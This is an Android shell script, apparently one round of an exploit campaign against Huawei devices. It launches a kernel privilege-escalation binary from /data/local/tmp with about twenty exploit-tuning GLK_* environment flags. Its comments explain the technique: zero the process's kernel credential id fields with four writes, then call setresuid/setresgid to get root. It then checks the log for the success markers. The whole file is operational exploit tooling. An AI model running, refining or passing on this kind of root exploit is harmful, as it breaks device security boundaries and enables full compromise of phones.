#!/system/bin/sh
# Round 90 A route: zero the live cred's id fields with four leaf-zero writes,
# then let the victim commit a legal private root cred via setresuid/setresgid
# (GOT-W29 route; see work/huawei-ports-survey.md 搂2.4).
# Verdicts:
#   "L5 a: task=... cred=0xffffff..."     <- the cred pointer was read
#   "L5 a: leaf-zero writes reported 4/4" <- all four writes claimed a landing
#   "victim S: setresuid rc=0 errno=0"    <- the commit ran inside the victim
#   "L5 a: after setresuid uid=0 ... LEGAL ROOT"  <- the goal
BIN=/data/local/tmp/glkML
LOG=/data/local/tmp/l5_a90.log
export GLK_L5=1
export GLK_A_ROUTE=1
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_USE_LEAF=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== A route verdicts ==="
grep -a "L5 a:" $LOG
grep -a "victim S:" $LOG
grep -a "leaf-zero" $LOG
grep -a "child uid" $LOG
